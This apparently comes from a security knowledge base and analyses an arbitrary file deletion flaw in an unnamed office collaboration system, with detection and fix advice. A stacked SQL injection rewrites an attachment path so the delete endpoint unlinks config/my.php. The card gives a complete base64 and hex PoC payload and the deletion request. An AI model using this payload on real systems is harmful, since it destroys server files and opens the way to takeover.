---
id: web-generic-file-inclusion-collab-office-sqli-sysfile-pathname-unlink-arbitrary-delete
title: 某协同办公系统 file-delete 接口信任 sys_file.pathname：用堆叠 SQL 注入改写附件记录路径后 unlink 任意文件（删 config/my.php 触发重装）
type: scenario
domain: web
path: web/generic/file-inclusion
technique: sqli-sysfile-pathname-update-unlink-arbitrary-delete
tags:
- php
- arbitrary-file-delete
- sqli
- unlink
- second-order
- file-table
- reinstall
- cms
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1474
  verified_at: '2026-12-21T14:45:57+08:00'
  notes: 已对照原文与图03/04核对：getByID 从 TABLE_FILE 读 pathname 拼 realPath、delete() 直接 unlink；堆叠注入 update sys_file set pathname ../../../config/my.php where id=1，含 base64 与 hex 解码一致；删 config/my.php 后系统重装；原文对 file-download-ID 仅一句带过已注明；getRealPathName 实现原文未给，卡内已写明边界，confidence=medium 合理；原文未给产品名与版本，affected_versions 未设；dedup 仅自匹配，相关卡非同链。未验证点：PoC 未执行。
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-collab-office-sqli-sysfile-pathname-unlink-arbitrary-delete/
draft: false
kb_aliases:
- 某协同办公系统 任意文件删除
- sys_file pathname 任意删除
- file-delete-ID unlink
- 改附件表路径 删除任意文件
- SQL 注入改库 任意文件删除
- 删 config my.php 触发重装
---

## 一句话结论

某协同办公系统的附件删除逻辑 `delete($fileID)` 先从 `sys_file` 表读出 `pathname`、拼成 `realPath` 后直接 `if(file_exists) unlink()`；而附件表可被该系统的堆叠 SQL 注入任意改写，于是先 `update sys_file set pathname='../../../config/my.php' where id=1`，再访问 `sys/file-delete-1` 即可让应用删掉任意文件。删掉配置文件（原文 `config/my.php`）后系统失去配置、回到重新安装流程，可衔接安装向导 Getshell；同理 `file-download-ID` 可任意文件下载。

## 原理

- **删除逻辑**（原文代码节选）：

  ```php
  public function getByID($fileID)
  {
      $file = $this->dao->findById($fileID)->from(TABLE_FILE)->fetch();
      $realPathName   = $this->getRealPathName($file->pathname);
      $file->realPath = $this->savePath . $realPathName;
      $file->webPath  = $this->webPath . $realPathName;
      return $this->processFile($file);
  }

  public function delete($fileID, $null = null)
  {
      $file = $this->getByID($fileID);
      if(file_exists($file->realPath)) unlink($file->realPath);
      $this->dao->delete()->from(TABLE_FILE)->where('id')->eq($file->id)->exec();
      return !dao::isError();
  }
  ```

- **路径完全来自数据库**：`$file->realPath = savePath . getRealPathName($file->pathname)`；`delete()` 不检查路径是否仍在保存目录内，`file_exists` 为真就直接 `unlink`。`sys_file`（`TABLE_FILE`）是普通数据表，可被堆叠 SQL 注入的 `update` 语句任意改写内容。
- **前置 SQL 注入**：`param`（base64 JSON）的 `orderBy` 在 `limit` 段未过滤（见关联卡），可堆叠执行 `update`；使用 `id limit 0,1;set @query=0x<hex>;prepare stmt from @query;execute stmt;` 时，hex 编码同时绕过了 `orderBy` 对 `_` 的过滤（`sys_file`、`pathname` 等标识符都带下划线）。
- **利用形态**：先上传一个小文件获得一条 `sys_file` 记录（原文 `file-edit-1` 页面显示的附件 ID 为 1），再用注入把该记录的 `pathname` 改为 `../../../config/my.php`；访问 `sys/file-delete-1` 时 `realPath = savePath . '../../../config/my.php'`，`file_exists` 为真即 `unlink`。
- **后果**：配置文件被删后应用没有配置，会重新进入安装流程（原文："此时删除了 my.php 文件之后，该系统将会重新安装"），可衔接安装向导配置字段代码注入（见关联卡）；原文另提到同样存在 `file-download-ID` 的任意文件下载（仅一句带过，未展开）。

## 触发条件

- `sys_file` 中已有一条附件记录（上传任意文件即可产生，如 `id=1`）。
- 具备可堆叠的 SQL 注入（见关联卡），能执行 `update sys_file ...`。
- 目标文件相对 `savePath` 可按 `../` 到达（PoC 用了三层 `../../../config/my.php`），且 Web 进程对该文件有删除权限。
- 能请求 `sys/file-delete-<ID>` 路由（原文未说明是否需要后台会话，演示为本机环境）。

## 利用步骤

1. 上传一个小文件作为"锚点"，在 `sys/file-edit-<ID>` 页面记下附件 ID（原文 ID=1）。
2. 通过 SQL 注入执行 `update sys_file set pathname='../../../config/my.php' where id=1`：原文把该 SQL 转 hex 后放进 `orderBy` 的 `limit` 段后执行（`set @query=0x...;prepare stmt from @query;execute stmt;`）。
3. 访问 `.../sys/file-delete-1`，触发 `delete(1)` → `unlink(savePath . '../../../config/my.php')`。
4. 配置文件消失后系统进入/提示重新安装；如需继续利用，转安装向导配置字段注入 Getshell（见关联卡）。
5. 把 `pathname` 换成其它相对路径可删其它文件；`file-download-<ID>` 预计可读任意文件（原文仅提及，未给 PoC）。

## PoC

原文最终 payload（`param` 的 base64 值）：

```text
eyJvcmRlckJ5IjoiaWQgbGltaXQgMCwxO3NldCBAcXVlcnk9MHg3NTcwNjQ2MTc0NjUyMDczNzk3MzVmNjY2OTZjNjUyMDczNjU3NDIwNzA2MTc0Njg2ZTYxNmQ2NTNkMjcyZTJlMmYyZTJlMmYyZTJlMmY2MzZmNmU2NjY5NjcyZjZkNzkyZTcwNjg3MDI3MjA3NzY4NjU3MjY1MjA2OTY0M2QzMTtwcmVwYXJlIHN0bXQgZnJvbSBAcXVlcnk7ZXhlY3V0ZSBzdG10OyIgfQ==
```

base64 解码后：

```json
{"orderBy":"id limit 0,1;set @query=0x757064617465207379735f66696c652073657420706174686e616d653d272e2e2f2e2e2f2e2e2f636f6e6669672f6d792e706870272077686572652069643d31;prepare stmt from @query;execute stmt;"}
```

其中 hex 解码为：

```sql
update sys_file set pathname='../../../config/my.php' where id=1
```

随后请求删除接口：

```http
GET /<app>/www/sys/file-delete-1 HTTP/1.1
Host: <target>
```

## 变体与关联

- 同类"SQL 注入控制库内路径 → unlink 任意文件"：[[web-generic-file-inclusion-jizhicms-deletepicall-hex-sqli-unlink]]（UNION 伪造行）、[[web-generic-file-inclusion-cms-image-url-second-order-unlink-delete]]（先入库后 unlink 的二次删除）。
- 前置注入卡：[[web-generic-sqli-collab-office-printtradeblock-orderby-limit-stacked-hex-blind]]。
- 后续 Getshell 卡：[[web-php-rce-collab-office-install-prefix-config-injection-getshell]]。
- 同产品 `file-download-<ID>` 的任意文件下载（原文一句带过）。
- 边界：原文未贴出 `getRealPathName()` 的实现（截图只到上传与 `file-edit-1`），无法确认它是否折叠或拒绝 `../`；若该方法规范化路径，则需另找带穿越的 `pathname` 形态，或改用同源 file-download 点验证。

## 检测与防御

- 修复：删除附件前对 `realpath(savePath . pathname)` 做前缀校验（必须位于上传目录内），写入 `pathname` 时规范化并拒绝 `..`；数据库写入参数化，杜绝堆叠 SQL。
- 加固：配置文件与安装目录不放 Web 根或只读挂载；安装完成即加安装锁并移除安装目录；Web 进程仅对上传目录可写。
- 检测：`sys_file.pathname` 出现 `../`、绝对路径或多级穿越；`file-delete-*` 请求与异常 SQL（`PREPARE`/`EXECUTE`/`UPDATE sys_file`）时间相近；配置文件缺失后安装页被访问。
